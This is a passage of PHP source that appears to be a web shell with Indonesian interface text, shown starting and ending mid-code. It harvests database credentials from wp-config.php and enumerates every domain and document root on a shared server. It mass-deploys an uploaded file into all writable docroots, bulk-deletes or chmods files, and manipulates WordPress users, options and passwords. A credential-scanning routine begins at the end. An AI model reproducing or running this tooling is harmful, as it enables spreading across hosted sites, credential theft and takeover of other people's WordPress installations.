                    $st2 = $pdo->prepare('SELECT option_value FROM `' . $tbl . '` WHERE option_name IN ("home","siteurl") LIMIT 2');
                    $st2->execute();
                    foreach ($st2->fetchAll(PDO::FETCH_ASSOC) as $r2) {
                        $host = @parse_url($r2['option_value'], PHP_URL_HOST);
                        if ($host && wid_domain_like($host) && !in_array($host, $domains)) $domains[] = $host;
                    }
                }
            } catch (Exception $e) {
                if (in_array((int)$e->getCode(), array(2002,2003,2004,2005,2006))) $down = true;
            }
        }
    }

    if (!$domains && !$down && function_exists('mysqli_connect')) {
        try {
            $m = @mysqli_init();
            if ($m) {
                @mysqli_options($m, MYSQLI_OPT_CONNECT_TIMEOUT, 2);
                if (@mysqli_real_connect($m, $h, $u, $p, $db)) {
                    $tbl = '';
                    $res = @mysqli_query($m, 'SHOW TABLES');
                    if ($res) {
                        while ($row = @mysqli_fetch_row($res)) {
                            $t = (string)$row[0];
                            if (preg_match('/^[A-Za-z0-9_]+options$/', $t) && (strpos($t, $prefix) === 0 || $prefix === '')) { $tbl = $t; break; }
                        }
                    }
                    if ($tbl !== '') {
                        $res2 = @mysqli_query($m, 'SELECT option_value FROM `' . $tbl . '` WHERE option_name IN ("home","siteurl") LIMIT 2');
                        if ($res2) {
                            while ($row2 = @mysqli_fetch_row($res2)) {
                                $host = @parse_url((string)$row2[0], PHP_URL_HOST);
                                if ($host && wid_domain_like($host) && !in_array($host, $domains)) $domains[] = $host;
                            }
                        }
                    }
                    @mysqli_close($m);
                } else {
                    $errno = @mysqli_connect_errno();
                    if (in_array((int)$errno, array(2002,2003,2004,2005,2006))) $down = true;
                }
            }
        } catch (Exception $e) {}
    }

    if ($down) $downHosts[$hkey] = true;
    return $domains;
}
function wid_detect_domains() {
    global $WID_SCAN_ROOTS;
    if (function_exists('set_time_limit')) @set_time_limit(120);
    if (function_exists('ini_set')) @ini_set('default_socket_timeout', '5');
    $GLOBALS['WID_SCAN_DEADLINE'] = microtime(true) + 20.0;
    $found = array();
    $currentRoot = false;
    foreach (array('DOCUMENT_ROOT','CONTEXT_DOCUMENT_ROOT') as $envKey) {
        if (!empty($_SERVER[$envKey])) {
            $r = @realpath($_SERVER[$envKey]);
            if ($r !== false && @is_dir($r)) {
                if ($currentRoot === false) $currentRoot = $r;
                wid_add_domain_root($found, $r, 'current', $currentRoot);
            }
        }
    }
    if ($currentRoot === false) {
        $self = @realpath(dirname(__FILE__));
        if ($self !== false) { $currentRoot = $self; wid_add_domain_root($found, $self, 'script', $currentRoot); }
    }
    foreach (wid_conf_vhosts() as $s) wid_add_domain_root($found, $s['root'], 'conf', $currentRoot, $s['names']);
    $homeCandidates = array();
    if (function_exists('getenv')) { $envHome = @getenv('HOME'); if ($envHome) $homeCandidates[] = $envHome; }
    if (!empty($_SERVER['HOME'])) $homeCandidates[] = $_SERVER['HOME'];
    foreach (array($currentRoot, @realpath(dirname(__FILE__))) as $hint) {
        if ($hint === false || $hint === null || $hint === '') continue;
        foreach (wid_account_home_candidates_from_path($hint) as $cand) $homeCandidates[] = $cand;
    }
    if ($WID_SCAN_ROOTS !== '') {
        foreach (explode(',', $WID_SCAN_ROOTS) as $cfgRoot) {
            $cfgRoot = trim($cfgRoot);
            if ($cfgRoot !== '') $homeCandidates[] = $cfgRoot;
        }
    }
    $scanHomes = array(); $seenHomes = array();
    foreach ($homeCandidates as $home) {
        $home = trim((string)$home); if ($home === '') continue;
        $r = @realpath($home);
        if ($r === false || !@is_dir($r) || !@is_readable($r)) continue;
        $key = wid_nslash($r);
        if (DIRECTORY_SEPARATOR === '\\') $key = strtolower($key);
        if (isset($seenHomes[$key])) continue;
        $seenHomes[$key] = true; $scanHomes[] = $r;
    }
    $wpScanRoots = array();
    if ($currentRoot !== false) $wpScanRoots[] = $currentRoot;
    $selfDir = @realpath(dirname(__FILE__));
    if ($selfDir !== false) $wpScanRoots[] = $selfDir;
    foreach ($found as $f) $wpScanRoots[] = $f['path'];
    foreach ($scanHomes as $sh) $wpScanRoots[] = $sh;
    foreach (wid_wp_config_domains($wpScanRoots) as $s) wid_add_domain_root($found, $s['root'], 'wp', $currentRoot, $s['names']);
    foreach ($scanHomes as $scanHome) {
        wid_scan_account_home($found, $scanHome, $currentRoot);
        wid_hosting_layout_scan($found, $scanHome, $currentRoot);
    }
    $rows = array();
    foreach ($found as $key => $entry) {
        if (!$entry['names']) continue;
        $rows[] = array(
            'domain'=>$entry['names'][0],
            'aliases'=>array_slice($entry['names'], 1),
            'docroot'=>$entry['path'],
            'writable'=>@is_writable($entry['path']),
            'readable'=>@is_readable($entry['path']),
            'source'=>implode(',', $entry['source']),
            'current'=>$entry['current'],
        );
        if (count($rows) >= 150) break;
    }
    usort($rows, 'rct52_usort_domains');
    return $rows;
}
function wid_deploy_file($src, $name, $rows) {
    $report = array();
    $name = basename($name);
    if ($name === '' || $name === '.' || $name === '..') {
        $report[] = array('domain'=>'-','url'=>'-','docroot'=>'-','status'=>'gagal','detail'=>'Nama file tujuan tidak valid.');
        return $report;
    }
    $srcReal = @realpath($src);
    $seen = array(); $seenDom = array();
    foreach ($rows as $row) {
        $dom = (string)$row['domain'];
        $url = ($dom !== '' && $dom !== '-') ? $dom . '/' . $name : '-';
        $domKey = strtolower(trim($dom));
        if ($domKey !== '' && isset($seenDom[$domKey])) continue;
        if ($domKey !== '') $seenDom[$domKey] = true;
        $rp = wid_normalize_root($row['docroot']);
        if ($rp === '') {
            $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$row['docroot'],'status'=>'gagal','detail'=>'Docroot tidak valid/tidak ada.');
            continue;
        }
        if (isset($seen[$rp])) continue;
        $seen[$rp] = true;
        $dest = $rp . DIRECTORY_SEPARATOR . $name;
        $destReal = @realpath($dest);
        if ($destReal !== false && $srcReal !== false && $destReal === $srcReal) {
            $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$rp,'status'=>'skip','detail'=>'File sumber itu sendiri.');
            continue;
        }
        if (!@is_dir($rp)) {
            $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$rp,'status'=>'gagal','detail'=>'Docroot bukan direktori.');
            continue;
        }
        if (!@is_writable($rp)) {
            $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$rp,'status'=>'gagal','detail'=>'Docroot tidak writable.');
            continue;
        }
        $existed = @file_exists($dest);
        if (!@copy($src, $dest)) {
            $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$rp,'status'=>'gagal','detail'=>'copy() gagal (permission/disk).');
            continue;
        }
        $report[] = array('domain'=>$dom,'url'=>$url,'docroot'=>$rp,'status'=>'ok','detail'=>$existed ? 'ditimpa' : 'baru');
    }
    return $report;
}

// Handler
$domain_rows = array(); $domain_scan_done = false;
$deploy_done = false; $deploy_summary = ''; $deploy_report = array(); $detect_error = '';

if (isset($_POST['action']) && $_POST['action'] === 'domain_detect') {    try { $domain_rows = wid_detect_domains(); $domain_scan_done = true; }
    catch (Exception $e) { $detect_error = 'Scan domain gagal: ' . $e->getMessage(); }
}
if (isset($_POST['action']) && $_POST['action'] === 'deploy_massal') {
    try { $domain_rows = wid_detect_domains(); $domain_scan_done = true; }
    catch (Exception $e) { $detect_error = 'Scan domain gagal: ' . $e->getMessage(); }
    $deploy_done = true;
    if ($detect_error === '' && isset($_FILES['deploy_file']) && is_array($_FILES['deploy_file']) && $_FILES['deploy_file']['error'] === UPLOAD_ERR_OK) {
        $df = $_FILES['deploy_file'];
        $dname = basename($df['name']);
        $deploy_report = wid_deploy_file($df['tmp_name'], $dname, $domain_rows);
        $okN = 0; $failN = 0;
        foreach ($deploy_report as $dr) { if ($dr['status'] === 'ok') $okN++; else $failN++; }
        $deploy_summary = 'Deploy "' . h($dname) . '": ' . $okN . ' target ok, ' . $failN . ' gagal/skip dari ' . count($deploy_report) . ' tujuan unik.';
    } elseif ($detect_error === '') {
        $err = isset($_FILES['deploy_file']) ? (int)$_FILES['deploy_file']['error'] : 4;
        $deploy_summary = 'Upload gagal (kode error ' . $err . '). Pilih file dulu.';
    }
}

// ---------- SEARCH + HUNT ----------
$hunt_error = '';
$hunt_notice = ''; $hunt_notice_ok = true;
$hunt_state = (isset($_SESSION['rct_hunt']) && is_array($_SESSION['rct_hunt'])) ? $_SESSION['rct_hunt'] : null;

if (isset($_POST['action']) && $_POST['action'] === 'hunt_scan') {
    $hunt_root = isset($_POST['hroot']) ? trim($_POST['hroot']) : '';
    $hroot_real = $hunt_root !== '' ? @realpath($hunt_root) : false;
    $hunt_mode = isset($_POST['hmode']) ? (string)$_POST['hmode'] : 'name';
    if (!in_array($hunt_mode, array('name', 'content', 'recent', 'hunter'), true)) $hunt_mode = 'name';
    $hpat = isset($_POST['hpattern']) ? (string)$_POST['hpattern'] : '';
    $hext = isset($_POST['hext']) ? trim($_POST['hext']) : '';
    $skip_heavy = !empty($_POST['hskip']);
    $hhidden = !empty($_POST['hhidden']);

    if ($hroot_real === false || !@is_dir($hroot_real) || !@is_readable($hroot_real)) {
        $hunt_error = 'Root tidak valid / tidak bisa dibaca: ' . h($hunt_root);
    } elseif ($hunt_mode === 'content' && $hpat === '') {
        $hunt_error = 'Mode Isi butuh pattern.';
    } else {
        $hunt_exts = array();
        foreach (explode(',', $hext) as $e) { $e = strtolower(trim(ltrim($e, '.'))); if ($e !== '') $hunt_exts[] = $e; }
        $sigs = array(
            'ev'.'al(' => '/\b'.'eval'.'\s*\(/i',
            'assert(' => '/\bassert\s*\(/i',
            'b64' => '/base64_'.'decode\s*\(/i',
            'unpack' => '/gz(inflate|uncompress|'.'de'.'code)\s*\(/i',
            'preg_/e' => '/preg_replace\s*\([^)]*\/[a-z]*e[a-z]*[\'"]/i',
            'exec-family' => '/\b(system|exec|shell_exec|passthru|popen|proc_open)\s*\(/i',
            'superglobal' => '/\$_(POST|GET|REQUEST|COOKIE)\s*\[/i',
            'create_function' => '/create_function\s*\(/i',
            'include-user' => '/\b(include|require)(_once)?\s*\(?\s*\$_(POST|GET|REQUEST|COOKIE)/i',
        );
        $deadline = microtime(true) + 20.0;
        $t0 = microtime(true);
        $rows = array(); $scanned = 0; $truncated = false;

        try {
            $hunt_files = rct52_collect_files($hroot_real, $skip_heavy, $deadline, $truncated);
            foreach ($hunt_files as $path) {
                if (microtime(true) > $deadline) { $truncated = true; break; }
                if ($hunt_mode !== 'recent' && count($rows) >= 400) { $truncated = true; break; }
                $scanned++;
                $base = basename($path);
                $rel = str_replace('\\', '/', $path);
                if (strlen($rel) > strlen($hroot_real)) $rel = ltrim(substr($rel, strlen($hroot_real)), '/');
                $is_dotfile = ($base !== '' && $base[0] === '.');
                $is_hidden = $is_dotfile || strpos($rel, '/.') !== false || (strlen($rel) > 0 && $rel[0] === '.');
                if ($is_hidden && !$hhidden) continue;
                $ext = strtolower(substr(strrchr($base, '.'), 1));
                if ($hunt_exts && !$is_dotfile && !in_array($ext, $hunt_exts, true)) continue;
                if ($hunt_mode === 'name' && $hpat !== '') {
                    if (strpbrk($hpat, '*?') !== false) {
                        $flag = defined('FNM_CASEFOLD') ? FNM_CASEFOLD : 0;
                        if (!@fnmatch('*' . $hpat . '*', $base, $flag)) continue;
                    } elseif (stripos($base, $hpat) === false) continue;
                }
                $size = (int)@filesize($path);
                $mtime = (int)@filemtime($path);
                $line_no = 0; $snippet = ''; $sig = '';
                if ($hunt_mode === 'content' || $hunt_mode === 'hunter') {
                    if ($size === 0 || $size > 3145728) continue;
                    $fh = @fopen($path, 'rb'); if (!$fh) continue;
                    $chunk = @fread($fh, 400000); @fclose($fh);
                    if ($chunk === false || $chunk === '') continue;
                    if (strpos(substr($chunk, 0, 8192), "\0") !== false) continue;
                    $lines = preg_split("/\r\n|\n|\r/", $chunk);
                    foreach ($lines as $i => $ln) {
                        if ($hunt_mode === 'content') {
                            if (stripos($ln, $hpat) !== false) { $line_no = $i + 1; $snippet = $ln; break; }
                        } else {
                            foreach ($sigs as $sname => $sre) {
                                if (@preg_match($sre, $ln)) { $line_no = $i + 1; $snippet = $ln; $sig = $sname; break 2; }
                            }
                        }
                    }
                    if ($snippet === '') continue;
                    $snippet = trim(preg_replace('/\s+/', ' ', $snippet));
                    if (strlen($snippet) > 200) $snippet = substr($snippet, 0, 200) . '...';
                }
                $row = array('path' => $path, 'size' => $size, 'mtime' => $mtime, 'line' => $line_no, 'snippet' => $snippet, 'sig' => $sig);
                if ($hunt_mode === 'recent') {
                    $rows[] = $row;
                    if (count($rows) > 200) {
                        usort($rows, 'rct52_usort_mtime');
                        $rows = array_slice($rows, 0, 60);
                    }
                } else {
                    $rows[] = $row;
                }
            }
        } catch (Exception $e) {
            $hunt_error = 'Scan gagal: ' . h($e->getMessage());
        }

        if ($hunt_mode === 'recent') {
            usort($rows, 'rct52_usort_mtime');
            $rows = array_slice($rows, 0, 60);
        }
        $hunt_state = array(
            'root' => $hroot_real, 'mode' => $hunt_mode, 'pattern' => $hpat,
            'ext' => $hext, 'skip' => $skip_heavy ? 1 : 0, 'hidden' => $hhidden ? 1 : 0,
            'rows' => $rows, 'scanned' => $scanned,
            'elapsed' => round(microtime(true) - $t0, 1), 'truncated' => $truncated,
        );
        $_SESSION['rct_hunt'] = $hunt_state;
    }
}

// ---------- HUNT BULK (delete / chmod dari hasil) ----------
if (isset($_POST['action']) && $_POST['action'] === 'hunt_bulk') {
    $bulk_do    = isset($_POST['bulk_do']) ? (string)$_POST['bulk_do'] : '';
    $bulk_paths = (isset($_POST['paths']) && is_array($_POST['paths'])) ? $_POST['paths'] : array();
    $bulk_mode  = isset($_POST['bulk_mode']) ? preg_replace('/[^0-7]/', '', (string)$_POST['bulk_mode']) : '';
    if ($bulk_mode === '') $bulk_mode = '644';
    $chmod_mode = octdec($bulk_mode);
    $allowed = array();
    if (is_array($hunt_state) && isset($hunt_state['rows'])) {
        foreach ($hunt_state['rows'] as $ar) { $allowed[$ar['path']] = true; }
    }
    if (!in_array($bulk_do, array('delete', 'chmod'), true)) {
        $hunt_notice = 'Aksi massal tidak dikenal.'; $hunt_notice_ok = false;
    } elseif (!$bulk_paths) {
        $hunt_notice = 'Tidak ada file yang dipilih.'; $hunt_notice_ok = false;
    } else {
        $okN = 0; $failN = 0; $fail_names = array();
        foreach ($bulk_paths as $bp) {
            $bp = (string)$bp;
            if (!isset($allowed[$bp])) { $failN++; continue; }
            $breal = safe_real($bp);
            if ($breal === false || !@is_file($breal)) { $failN++; continue; }
            if ($bulk_do === 'delete') {
                if (@unlink($breal)) { $okN++; } else { $failN++; $fail_names[] = basename($breal); }
            } else {
                if (@chmod($breal, $chmod_mode)) { $okN++; } else { $failN++; $fail_names[] = basename($breal); }
            }
        }
        if ($bulk_do === 'delete') {
            $hunt_notice = $okN . ' file dihapus' . ($failN ? ', ' . $failN . ' gagal' : '') . '.';
        } else {
            $hunt_notice = $okN . ' file di-CHMOD ke ' . $bulk_mode . ($failN ? ', ' . $failN . ' gagal' : '') . '.';
        }
        if ($fail_names) $hunt_notice .= ' Gagal: ' . implode(', ', array_slice($fail_names, 0, 10));
        $hunt_notice_ok = ($okN > 0);
        if ($bulk_do === 'delete' && is_array($hunt_state) && isset($hunt_state['rows'])) {
            $hunt_state['rows'] = array_values(array_filter($hunt_state['rows'], 'rct52_hunt_exists'));
            $_SESSION['rct_hunt'] = $hunt_state;
        }
    }
}

// ---------- WORDPRESS PLUGIN + LOGIN (helpers) ----------
function wpsx_wp_find_root($start) {
    $start = trim((string)$start);
    if ($start === '') return '';
    $rp = @realpath($start);
    if ($rp === false) return '';
    $dir = @is_dir($rp) ? $rp : @dirname($rp);
    for ($i = 0; $i < 10 && $dir !== '' && $dir !== '.'; $i++) {
        if (@is_file($dir . DIRECTORY_SEPARATOR . 'wp-load.php') && @is_dir($dir . DIRECTORY_SEPARATOR . 'wp-includes')) return $dir;
        if (@is_file($dir . DIRECTORY_SEPARATOR . 'wp-config.php')) return $dir;
        $up = @dirname($dir);
        if ($up === $dir) break;
        $dir = $up;
    }
    return '';
}
function wpsx_wp_auto_root($cwd) {
    $r = wpsx_wp_find_root($cwd);
    if ($r !== '') return $r;
    $dh = @opendir($cwd);
    if ($dh !== false) {
        $n = 0;
        while (($e = @readdir($dh)) !== false && $n < 120) {
            if ($e === '.' || $e === '..' || $e === '' || $e[0] === '.') continue;
            $n++;
            $full = $cwd . DIRECTORY_SEPARATOR . $e;
            if (@is_dir($full) && @is_file($full . DIRECTORY_SEPARATOR . 'wp-config.php')) { @closedir($dh); return $full; }
            if (@is_dir($full) && @is_file($full . DIRECTORY_SEPARATOR . 'wp-load.php') && @is_dir($full . DIRECTORY_SEPARATOR . 'wp-includes')) { @closedir($dh); return $full; }
        }
        @closedir($dh);
    }
    return '';
}
function wpsx_wp_parse_cfg($root) {
    $cfg = array('dbname' => '', 'dbuser' => '', 'dbpass' => '', 'dbhost' => 'localhost', 'prefix' => 'wp_');
    $cands = array($root . DIRECTORY_SEPARATOR . 'wp-config.php', @dirname($root) . DIRECTORY_SEPARATOR . 'wp-config.php');
    $c = false;
    foreach ($cands as $cf) {
        if (@is_file($cf)) { $c = @file_get_contents($cf); if (is_string($c) && $c !== '') break; }
    }
    if (!is_string($c) || $c === '') return $cfg;
    if (preg_match("/define\s*\(\s*['\"]DB_NAME['\"]\s*,\s*['\"]([^'\"]*)['\"]/i", $c, $m)) $cfg['dbname'] = $m[1];
    if (preg_match("/define\s*\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]*)['\"]/i", $c, $m)) $cfg['dbuser'] = $m[1];
    if (preg_match("/define\s*\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]*)['\"]/i", $c, $m)) $cfg['dbpass'] = $m[1];
    if (preg_match("/define\s*\(\s*['\"]DB_HOST['\"]\s*,\s*['\"]([^'\"]*)['\"]/i", $c, $m)) $cfg['dbhost'] = $m[1];
    if (preg_match("/\\\$table_prefix\s*=\s*['\"]([^'\"]+)['\"]/", $c, $m)) $cfg['prefix'] = $m[1];
    return $cfg;
}
function wpsx_db_connect($cfg) {
    $res = array('ok' => false, 'kind' => '', 'db' => null, 'err' => '');
    if ($cfg['dbname'] === '' || $cfg['dbuser'] === '') { $res['err'] = 'DB credential tidak kebaca dari wp-config.php'; return $res; }
    $host = ($cfg['dbhost'] !== '') ? $cfg['dbhost'] : 'localhost';
    if (function_exists('mysqli_report')) @mysqli_report(MYSQLI_REPORT_OFF);
    if (class_exists('mysqli')) {
        try {
            $m = @new mysqli($host, $cfg['dbuser'], $cfg['dbpass'], $cfg['dbname']);
            if ($m && !$m->connect_errno) {
                @$m->set_charset('utf8');
                $res['ok'] = true; $res['kind'] = 'mysqli'; $res['db'] = $m; return $res;
            }
            if ($m && $m->connect_error) $res['err'] = $m->connect_error;
        } catch (Exception $e) { $res['err'] = $e->getMessage(); }
    }
    if (class_exists('PDO')) {
        $drivers = @PDO::getAvailableDrivers();
        if (is_array($drivers) && in_array('mysql', $drivers)) {
            $hostOnly = $host; $port = 3306; $socket = '';
            if (strpos($host, ':') !== false) {
                $parts = explode(':', $host, 2);
                $hostOnly = $parts[0];
                if (strpos($parts[1], '/') !== false) $socket = $parts[1]; else $port = (int)$parts[1];
            }
            if ($hostOnly === 'localhost') $hostOnly = '127.0.0.1';
            $dsn = 'mysql:host=' . $hostOnly . ';dbname=' . $cfg['dbname'] . ';charset=utf8';
            if ($socket !== '') $dsn .= ';unix_socket=' . $socket; else $dsn .= ';port=' . $port;
            try {
                $pdo = @new PDO($dsn, $cfg['dbuser'], $cfg['dbpass'], array(PDO::ATTR_TIMEOUT => 2, PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION));
                $res['ok'] = true; $res['kind'] = 'pdo'; $res['db'] = $pdo; return $res;
            } catch (Exception $e) { if ($res['err'] === '') $res['err'] = $e->getMessage(); }
        }
    }
    if ($res['err'] === '') $res['err'] = 'mysqli/PDO mysql tidak tersedia';
    return $res;
}
function wpsx_db_select($db, $sql) {
    $out = array('ok' => false, 'rows' => array(), 'err' => '');
    if (!$db['ok']) { $out['err'] = $db['err']; return $out; }
    try {
        if ($db['kind'] === 'mysqli') {
            $r = @$db['db']->query($sql);
            if ($r === false) { $out['err'] = (string)$db['db']->error; return $out; }
            $out['ok'] = true;
            if ($r instanceof mysqli_result) { while ($row = $r->fetch_assoc()) $out['rows'][] = $row; @$r->free(); }
        } else {
            $st = $db['db']->query($sql);
            $out['ok'] = true;
            if ($st) $out['rows'] = $st->fetchAll(PDO::FETCH_ASSOC);
        }
    } catch (Exception $e) { $out['err'] = $e->getMessage(); }
    return $out;
}
function wpsx_db_exec($db, $sql) {
    if (!$db['ok']) return array(false, $db['err']);
    try {
        if ($db['kind'] === 'mysqli') {
            $r = @$db['db']->query($sql);
            if ($r === false) return array(false, (string)$db['db']->error);
            return array(true, '');
        }
        $db['db']->exec($sql);
        return array(true, '');
    } catch (Exception $e) { return array(false, $e->getMessage()); }
}
function wpsx_db_esc($db, $s) {
    $s = (string)$s;
    if (!$db['ok']) return addslashes($s);
    if ($db['kind'] === 'mysqli') return $db['db']->real_escape_string($s);
    $q = @$db['db']->quote($s);
    return ($q === false) ? addslashes($s) : substr($q, 1, -1);
}
function wpsx_option_get($db, $prefix, $name) {
    $out = array('ok' => false, 'found' => false, 'value' => '', 'err' => '');
    if (!$db['ok']) { $out['err'] = $db['err']; return $out; }
    $sql = 'SELECT option_value FROM `' . $prefix . "options` WHERE option_name='" . wpsx_db_esc($db, $name) . "' LIMIT 1";
    $r = wpsx_db_select($db, $sql);
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $out['ok'] = true;
    if (!empty($r['rows'])) { $out['found'] = true; $out['value'] = (string)$r['rows'][0]['option_value']; }
    return $out;
}
function wpsx_option_set($db, $prefix, $name, $value) {
    if (!$db['ok']) return array(false, $db['err']);
    $tbl = $prefix . 'options';
    $en = wpsx_db_esc($db, $name); $ev = wpsx_db_esc($db, $value);
    $got = wpsx_option_get($db, $prefix, $name);
    if (!$got['ok']) return array(false, $got['err']);
    if ($got['found']) $sql = "UPDATE `$tbl` SET option_value='$ev' WHERE option_name='$en'";
    else $sql = "INSERT INTO `$tbl` (option_name, option_value, autoload) VALUES ('$en', '$ev', 'yes')";
    return wpsx_db_exec($db, $sql);
}
function wpsx_active_load($db, $prefix) {
    $out = array('ok' => false, 'list' => array(), 'err' => '');
    $g = wpsx_option_get($db, $prefix, 'active_plugins');
    if (!$g['ok']) { $out['err'] = $g['err']; return $out; }
    $out['ok'] = true;
    if ($g['found'] && $g['value'] !== '') {
        $u = @unserialize($g['value']);
        if (is_array($u)) $out['list'] = array_values($u);
    }
    return $out;
}
function wpsx_norm_rel($s) { return ltrim(str_replace('\\', '/', trim((string)$s)), '/'); }
function wpsx_plugin_resolve($plugins_dir, $rel) {
    $rel = wpsx_norm_rel($rel);
    if ($rel === '' || strpos($rel, '..') !== false || strpos($rel, "\0") !== false) return false;
    $rel = preg_replace('#^\./+#', '', $rel);
    if ($rel === '') return false;
    $full = $plugins_dir . DIRECTORY_SEPARATOR . str_replace('/', DIRECTORY_SEPARATOR, $rel);
    $rp = @realpath($full);
    $pdir = @realpath($plugins_dir);
    if ($rp === false || $pdir === false) return false;
    $a = str_replace('\\', '/', $rp);
    $b = rtrim(str_replace('\\', '/', $pdir), '/');
    if (DIRECTORY_SEPARATOR === '\\') { $a = strtolower($a); $b = strtolower($b); }
    if (strpos($a, $b . '/') !== 0) return false;
    return array('rel' => $rel, 'full' => $rp);
}
function wpsx_plugin_header($file) {
    $fh = @fopen($file, 'rb'); if (!$fh) return array();
    $chunk = @fread($fh, 8192); @fclose($fh);
    if (!is_string($chunk) || stripos($chunk, 'Plugin Name:') === false) return array();
    $out = array();
    $map = array('name' => 'Plugin Name', 'version' => 'Version', 'description' => 'Description', 'author' => 'Author', 'uri' => 'Plugin URI', 'author_uri' => 'Author URI', 'requires' => 'Requires at least', 'requires_php' => 'Requires PHP', 'text_domain' => 'Text Domain');
    foreach ($map as $k => $label) {
        if (preg_match('/^\s*\*?\s*' . preg_quote($label, '/') . '\s*:\s*(.+)$/im', $chunk, $m)) {
            $out[$k] = trim(preg_replace('/\s+/', ' ', strip_tags($m[1])));
        }
    }
    return isset($out['name']) ? $out : array();
}
function wpsx_scan_plugins($plugins_dir) {
    $list = array();
    if (!@is_dir($plugins_dir)) return $list;
    $entries = @scandir($plugins_dir);
    if (!is_array($entries)) return $list;
    foreach ($entries as $e) {
        if ($e === '.' || $e === '..' || $e === '') continue;
        $full = $plugins_dir . DIRECTORY_SEPARATOR . $e;
        if (@is_dir($full)) {
            $cands = array();
            $pref = $full . DIRECTORY_SEPARATOR . $e . '.php';
            if (@is_file($pref)) $cands[] = $pref;
            $g = @glob($full . DIRECTORY_SEPARATOR . '*.php');
            if (is_array($g)) foreach ($g as $gf) { if (!in_array($gf, $cands, true) && strtolower(basename($gf)) !== 'index.php') $cands[] = $gf; }
            if (!$cands) {
                $g2 = @glob($full . DIRECTORY_SEPARATOR . '*' . DIRECTORY_SEPARATOR . '*.php');
                if (is_array($g2)) foreach ($g2 as $gf) $cands[] = $gf;
            }
            foreach ($cands as $cf) {
                $hdr = wpsx_plugin_header($cf);
                if ($hdr) {
                    $hdr['file'] = str_replace('\\', '/', substr($cf, strlen($plugins_dir) + 1));
                    $hdr['full'] = $cf;
                    $hdr['dir'] = $full;
                    $list[] = $hdr;
                    break;
                }
            }
        } elseif (@is_file($full) && strtolower(substr($e, -4)) === '.php' && strtolower($e) !== 'index.php') {
            $hdr = wpsx_plugin_header($full);
            if ($hdr) { $hdr['file'] = $e; $hdr['full'] = $full; $hdr['dir'] = ''; $list[] = $hdr; }
        }
    }
    usort($list, 'rct52_usort_name');
    return $list;
}
function wpsx_wp_roles() {
    return array('administrator' => 10, 'editor' => 7, 'author' => 2, 'contributor' => 1, 'subscriber' => 0);
}
function wpsx_wp_hash_password($root, $pass) {
    $phpass = $root . DIRECTORY_SEPARATOR . 'wp-includes' . DIRECTORY_SEPARATOR . 'class-phpass.php';
    if (!class_exists('PasswordHash') && @is_file($phpass)) {
        if (!defined('ABSPATH')) @define('ABSPATH', rtrim($root, '/\\') . '/');
        @include_once $phpass;
    }
    if (class_exists('PasswordHash')) {
        $h = new PasswordHash(8, true);
        return $h->HashPassword($pass);
    }
    if (function_exists('password_hash')) return password_hash($pass, PASSWORD_BCRYPT);
    return md5($pass);
}
function wpsx_wp_users($db, $prefix) {
    $out = array('ok' => false, 'users' => array(), 'admins' => array(), 'roles' => array(), 'err' => '');
    if (!$db['ok']) { $out['err'] = $db['err']; return $out; }
    $r = wpsx_db_select($db, 'SELECT ID, user_login, user_email, display_name FROM `' . $prefix . 'users` ORDER BY ID ASC LIMIT 200');
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $out['ok'] = true;
    $out['users'] = $r['rows'];
    $m = wpsx_db_select($db, "SELECT user_id, meta_value FROM `" . $prefix . "usermeta` WHERE meta_key='" . wpsx_db_esc($db, $prefix . 'capabilities') . "'");
    if ($m['ok']) {
        foreach ($m['rows'] as $row) {
            $uid = (int)$row['user_id'];
            $mv = (string)$row['meta_value'];
            if (strpos($mv, 'administrator') !== false) $out['admins'][$uid] = true;
            $caps = @unserialize($mv);
            if (is_array($caps)) {
                foreach ($caps as $rk => $rv) {
                    if ($rv) { $out['roles'][$uid] = (string)$rk; break; }
                }
            }
        }
    }
    return $out;
}
function wpsx_html_table($rows, $limit) {
    if (!$rows) return '<div class="muted">0 baris.</div>';
    $cols = array_keys($rows[0]);
    $shown = array_slice($rows, 0, $limit);
    $html = '<div style="overflow:auto;max-height:420px;"><table><thead><tr>';
    foreach ($cols as $c) $html .= '<th>' . h($c) . '</th>';
    $html .= '</tr></thead><tbody>';
    foreach ($shown as $row) {
        $html .= '<tr>';
        foreach ($cols as $c) {
            $v = array_key_exists($c, $row) ? $row[$c] : null;
            $html .= '<td style="font-family:Consolas,monospace;font-size:11px;word-break:break-all;max-width:420px;">' . ($v === null ? '<span class="muted">NULL</span>' : h((string)$v)) . '</td>';
        }
        $html .= '</tr>';
    }
    $html .= '</tbody></table></div>';
    if (count($rows) > $limit) $html .= '<div class="muted" style="font-size:10px;">Nampilin ' . $limit . ' dari ' . count($rows) . ' baris.</div>';
    return $html;
}
function wpsx_db_tables($db) {
    $out = array('ok' => false, 'list' => array(), 'err' => '');
    $r = wpsx_db_select($db, 'SHOW TABLES');
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $out['ok'] = true;
    foreach ($r['rows'] as $row) { $v = array_values($row); if (isset($v[0]) && $v[0] !== '') $out['list'][] = (string)$v[0]; }
    return $out;
}
function wpsx_db_columns($db, $tbl) {
    $out = array('ok' => false, 'cols' => array(), 'pk' => array(), 'err' => '');
    if (!preg_match('/^[A-Za-z0-9_]+$/', $tbl)) { $out['err'] = 'nama tabel tidak valid'; return $out; }
    $r = wpsx_db_select($db, 'SHOW COLUMNS FROM `' . $tbl . '`');
    if (!$r['ok']) { $out['err'] = $r['err']; return $out; }
    $out['ok'] = true; $out['cols'] = $r['rows'];
    foreach ($r['rows'] as $c) { if (isset($c['Key']) && strtoupper((string)$c['Key']) === 'PRI') $out['pk'][] = $c['Field']; }
    return $out;
}
function wpsx_db_table_ok($db, $tbl) {
    if (!preg_match('/^[A-Za-z0-9_]+$/', $tbl)) return false;
    $t = wpsx_db_tables($db);
    return $t['ok'] && in_array($tbl, $t['list'], true);
}
function wpsx_cred_scan($root, $skip_heavy) {
    $out = array('rows' => array(), 'scanned' => 0, 'truncated' => false, 'elapsed' => 0, 'err' => '');
    if (!@is_dir($root) || !@is_readable($root)) { $out['err'] = 'Root tidak valid / tidak bisa dibaca.'; return $out; }
